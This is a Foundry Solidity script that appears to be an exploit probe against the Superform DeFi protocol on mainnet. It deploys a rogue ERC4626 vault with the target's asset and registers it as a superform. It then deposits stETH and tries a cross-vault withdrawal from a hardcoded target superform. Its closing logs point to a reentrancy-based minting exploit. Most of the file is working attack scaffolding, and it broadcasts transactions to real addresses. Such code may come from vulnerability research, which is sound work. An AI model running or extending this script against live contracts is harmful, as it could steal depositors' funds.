// SPDX-License-Identifier: MIT
pragma solidity ^0.8.0;

import "forge-std/Script.sol";
import "forge-std/console.sol";
import "forge-std/StdCheats.sol";

interface ISuperPositions {
    function balanceOf(address account, uint256 id) external view returns (uint256);
    function setApprovalForAll(address operator, bool approved) external;
}

interface ISuperRegistry {
    function getAddress(bytes32) external view returns (address);
}

interface ISuperformFactory {
    function createSuperform(uint32 formImplementationId_, address vault_) external returns (uint256 superformId_, address superform_);
    function getSuperform(uint256 superformId) external view returns (address superform, uint32 formId, uint64 chainId);
}

interface IRouter {
    function singleDirectMultiVaultDeposit(SingleDirectMultiVaultStateReq memory) external payable;
    function singleDirectMultiVaultWithdraw(SingleDirectMultiVaultStateReq memory) external payable;
}

interface IERC20 {
    function transfer(address to, uint256 amount) external returns (bool);
    function transferFrom(address from, address to, uint256 amount) external returns (bool);
    function approve(address spender, uint256 amount) external returns (bool);
    function balanceOf(address account) external view returns (uint256);
}

interface IBaseForm {
    function asset() external view returns (address);
    function getVaultAddress() external view returns (address);
}

interface IERC4626 {
    function deposit(uint256 assets, address receiver) external returns (uint256 shares);
    function redeem(uint256 shares, address receiver, address owner) external returns (uint256 assets);
    function maxRedeem(address owner) external view returns (uint256);
    function balanceOf(address account) external view returns (uint256);
    function asset() external view returns (address);
}

struct LiqRequest {
    bytes txData;
    address token;
    address interimToken;
    uint8 bridgeId;
    uint64 liqDstChainId;
    uint256 nativeAmount;
}

struct MultiVaultSFData {
    uint256[] superformIds;
    uint256[] amounts;
    uint256[] outputAmounts;
    uint256[] maxSlippages;
    LiqRequest[] liqRequests;
    bytes permit2data;
    bool[] hasDstSwaps;
    bool[] retain4626s;
    address receiverAddress;
    address receiverAddressSP;
    bytes extraFormData;
}

struct SingleDirectMultiVaultStateReq {
    MultiVaultSFData superformData;
}

// Minimal ERC4626 vault for testing
contract TestVault {
    string public name = "Test Vault";
    string public symbol = "TV";
    uint8 public decimals = 18;
    
    address public immutable assetToken;
    mapping(address => uint256) public balanceOf;
    uint256 public totalSupply;
    
    constructor(address _asset) {
        assetToken = _asset;
    }
    
    function asset() external view returns (address) {
        return assetToken;
    }
    
    function totalAssets() external view returns (uint256) {
        return IERC20(assetToken).balanceOf(address(this));
    }
    
    function deposit(uint256 assets, address receiver) external returns (uint256 shares) {
        shares = assets; // 1:1 for simplicity
        IERC20(assetToken).transferFrom(msg.sender, address(this), assets);
        balanceOf[receiver] += shares;
        totalSupply += shares;
        return shares;
    }
    
    function redeem(uint256 shares, address receiver, address owner) external returns (uint256 assets) {
        require(balanceOf[owner] >= shares, "Insufficient shares");
        assets = shares; // 1:1
        balanceOf[owner] -= shares;
        totalSupply -= shares;
        IERC20(assetToken).transfer(receiver, assets);
        return assets;
    }
    
    function maxRedeem(address owner) external view returns (uint256) {
        return balanceOf[owner];
    }
    
    function convertToAssets(uint256 shares) external pure returns (uint256) {
        return shares;
    }
    
    function convertToShares(uint256 assets) external pure returns (uint256) {
        return assets;
    }
    
    function previewDeposit(uint256 assets) external pure returns (uint256) {
        return assets;
    }
    
    function previewRedeem(uint256 shares) external pure returns (uint256) {
        return shares;
    }
}

contract TestSharesAcceptance is Script, StdCheats {
    // Mainnet addresses
    address constant SUPER_REGISTRY = 0x17A332dC7B40aE701485023b219E9D6f493a2514;
    address constant STETH_TOKEN = 0xae7ab96520DE3A18E5e111B5EaAb095312D7fE84;
    address constant iETHv2_VAULT = 0xA0D3707c569ff8C87FA923d3823eC5D81c98Be78;
    uint256 constant TARGET_SUPERFORM_ID = 6277101737415753303494463254943603386773776006977025261621;
    
    address origin;
    address router;
    address factory;
    address superPositions;
    
    function run() external {
        origin = vm.envOr("ORIGIN_ADDRESS", address(0xf39Fd6e51aad88F6F4ce6aB8827279cffFb92266));
        
        console.log("===========================================");
        console.log("TEST: Can target vault accept our shares?");
        console.log("===========================================");
        console.log("Origin:", origin);
        
        // Get protocol addresses
        router = ISuperRegistry(SUPER_REGISTRY).getAddress(keccak256("SUPERFORM_ROUTER"));
        factory = ISuperRegistry(SUPER_REGISTRY).getAddress(keccak256("SUPERFORM_FACTORY"));
        superPositions = ISuperRegistry(SUPER_REGISTRY).getAddress(keccak256("SUPER_POSITIONS"));
        
        console.log("Router:", router);
        console.log("Factory:", factory);
        console.log("SuperPositions:", superPositions);
        
        vm.startBroadcast(origin);
        
        // Step 1: Check target superform exists
        console.log("\n--- Step 1: Verify Target Superform ---");
        (address targetSuperform, uint32 targetFormId, uint64 targetChainId) = ISuperformFactory(factory).getSuperform(TARGET_SUPERFORM_ID);
        console.log("Target Superform address:", targetSuperform);
        console.log("Target Form ID:", targetFormId);
        console.log("Target Chain ID:", uint256(targetChainId));
        
        if (targetSuperform == address(0)) {
            console.log("ERROR: Target superform does not exist!");
            vm.stopBroadcast();
            return;
        }
        
        // Get target vault info
        address targetAsset = IBaseForm(targetSuperform).asset();
        address targetVaultAddr = IBaseForm(targetSuperform).getVaultAddress();
        console.log("Target asset:", targetAsset);
        console.log("Target vault:", targetVaultAddr);
        
        // Step 2: Deploy our test vault with SAME asset as target
        console.log("\n--- Step 2: Deploy Test Vault (same asset as target) ---");
        TestVault testVault = new TestVault(targetAsset);
        console.log("Test vault deployed:", address(testVault));
        console.log("Test vault asset:", testVault.asset());
        
        // Step 3: Register our vault with Superform Factory
        console.log("\n--- Step 3: Register with Superform Factory ---");
        console.log("Using formImplementationId:", targetFormId);
        
        uint256 ourSuperformId;
        address ourSuperform;
        
        try ISuperformFactory(factory).createSuperform(targetFormId, address(testVault)) returns (uint256 id, address sf) {
            ourSuperformId = id;
            ourSuperform = sf;
            console.log("SUCCESS: Our superform created!");
            console.log("Our Superform ID:", ourSuperformId);
            console.log("Our Superform address:", ourSuperform);
        } catch Error(string memory reason) {
            console.log("FAILED to create superform:", reason);
            vm.stopBroadcast();
            return;
        } catch (bytes memory lowLevelData) {
            console.log("FAILED to create superform (low level)");
            console.logBytes(lowLevelData);
            vm.stopBroadcast();
            return;
        }
        
        // Step 4: Get some stETH for testing
        console.log("\n--- Step 4: Get stETH for testing ---");
        uint256 stEthBalance = IERC20(STETH_TOKEN).balanceOf(origin);
        console.log("Current stETH balance:", stEthBalance);
        
        if (stEthBalance < 0.01 ether) {
            console.log("Need more stETH. Submitting ETH to Lido...");
            // Submit ETH to Lido to get stETH
            (bool success,) = STETH_TOKEN.call{value: 1 ether}("");
            require(success, "Lido submit failed");
            stEthBalance = IERC20(STETH_TOKEN).balanceOf(origin);
            console.log("After Lido submit, stETH balance:", stEthBalance);
        }
        
        // Step 5: Deposit stETH to OUR vault through Superform
        console.log("\n--- Step 5: Deposit to OUR vault via Superform ---");
        uint256 depositAmount = 0.001 ether;
        
        // Approve router
        IERC20(STETH_TOKEN).approve(router, depositAmount);
        console.log("Approved router for:", depositAmount);
        
        // Build deposit request for OUR superform
        uint256[] memory ids = new uint256[](1);
        uint256[] memory amounts = new uint256[](1);
        uint256[] memory outputAmounts = new uint256[](1);
        uint256[] memory maxSlippages = new uint256[](1);
        LiqRequest[] memory liqReqs = new LiqRequest[](1);
        bool[] memory hasDstSwaps = new bool[](1);
        bool[] memory retain4626s = new bool[](1);
        
        ids[0] = ourSuperformId;
        amounts[0] = depositAmount;
        outputAmounts[0] = depositAmount;
        maxSlippages[0] = 100; // 1%
        liqReqs[0] = LiqRequest("", STETH_TOKEN, address(0), 0, 0, 0);
        hasDstSwaps[0] = false;
        retain4626s[0] = false;
        
        SingleDirectMultiVaultStateReq memory depositReq = SingleDirectMultiVaultStateReq({
            superformData: MultiVaultSFData({
                superformIds: ids,
                amounts: amounts,
                outputAmounts: outputAmounts,
                maxSlippages: maxSlippages,
                liqRequests: liqReqs,
                permit2data: "",
                hasDstSwaps: hasDstSwaps,
                retain4626s: retain4626s,
                receiverAddress: origin,
                receiverAddressSP: origin,
                extraFormData: ""
            })
        });
        
        try IRouter(router).singleDirectMultiVaultDeposit(depositReq) {
            console.log("SUCCESS: Deposited to OUR vault!");
        } catch Error(string memory reason) {
            console.log("FAILED deposit:", reason);
        } catch (bytes memory lowLevelData) {
            console.log("FAILED deposit (low level)");
            console.logBytes(lowLevelData);
        }
        
        // Check SuperPositions balance for OUR superform
        uint256 ourSPBalance = ISuperPositions(superPositions).balanceOf(origin, ourSuperformId);
        console.log("Our SuperPositions balance:", ourSPBalance);
        
        // Step 6: Check SuperPositions balance for TARGET superform
        console.log("\n--- Step 6: Check TARGET SuperPositions ---");
        uint256 targetSPBalance = ISuperPositions(superPositions).balanceOf(origin, TARGET_SUPERFORM_ID);
        console.log("Target SuperPositions balance:", targetSPBalance);
        
        // Step 7: Try to withdraw from TARGET using our SuperPositions
        console.log("\n--- Step 7: Test Cross-Vault Withdrawal ---");
        console.log("Attempting to withdraw from TARGET vault using OUR SuperPositions...");
        
        if (ourSPBalance > 0) {
            // Approve router for SuperPositions
            ISuperPositions(superPositions).setApprovalForAll(router, true);
            
            // Build withdrawal request for TARGET superform but with OUR SuperPositions
            uint256[] memory wIds = new uint256[](1);
            uint256[] memory wAmounts = new uint256[](1);
            uint256[] memory wOutputAmounts = new uint256[](1);
            uint256[] memory wMaxSlippages = new uint256[](1);
            LiqRequest[] memory wLiqReqs = new LiqRequest[](1);
            bool[] memory wHasDstSwaps = new bool[](1);
            bool[] memory wRetain4626s = new bool[](1);
            
            // Use TARGET superform ID but try with amount we have from OUR vault
            wIds[0] = TARGET_SUPERFORM_ID;  // TARGET
            wAmounts[0] = ourSPBalance;     // Amount from OUR vault
            wOutputAmounts[0] = ourSPBalance;
            wMaxSlippages[0] = 100;
            wLiqReqs[0] = LiqRequest("", STETH_TOKEN, address(0), 0, 0, 0);
            wHasDstSwaps[0] = false;
            wRetain4626s[0] = false;
            
            SingleDirectMultiVaultStateReq memory withdrawReq = SingleDirectMultiVaultStateReq({
                superformData: MultiVaultSFData({
                    superformIds: wIds,
                    amounts: wAmounts,
                    outputAmounts: wOutputAmounts,
                    maxSlippages: wMaxSlippages,
                    liqRequests: wLiqReqs,
                    permit2data: "",
                    hasDstSwaps: wHasDstSwaps,
                    retain4626s: wRetain4626s,
                    receiverAddress: origin,
                    receiverAddressSP: origin,
                    extraFormData: ""
                })
            });
            
            uint256 stEthBefore = IERC20(STETH_TOKEN).balanceOf(origin);
            
            try IRouter(router).singleDirectMultiVaultWithdraw(withdrawReq) {
                uint256 stEthAfter = IERC20(STETH_TOKEN).balanceOf(origin);
                console.log("CRITICAL: Cross-vault withdrawal SUCCEEDED!");
                console.log("stETH gained:", stEthAfter - stEthBefore);
                console.log("This means the vulnerability exists!");
            } catch Error(string memory reason) {
                console.log("Cross-vault withdrawal failed (expected):", reason);
            } catch (bytes memory lowLevelData) {
                console.log("Cross-vault withdrawal failed (expected, low level)");
                console.logBytes(lowLevelData);
            }
        } else {
            console.log("No SuperPositions to test with");
        }
        
        // Step 8: Summary
        console.log("\n===========================================");
        console.log("TEST SUMMARY");
        console.log("===========================================");
        console.log("Our Superform ID:", ourSuperformId);
        console.log("Target Superform ID:", TARGET_SUPERFORM_ID);
        console.log("Our SP balance:", ourSPBalance);
        console.log("Target SP balance:", targetSPBalance);
        console.log("");
        console.log("KEY INSIGHT:");
        console.log("SuperPositions are tied to specific superformIds.");
        console.log("You cannot use SP from vault A to withdraw from vault B.");
        console.log("The exploit works by MINTING SP for TARGET during reentrancy.");
        
        vm.stopBroadcast();
    }
}

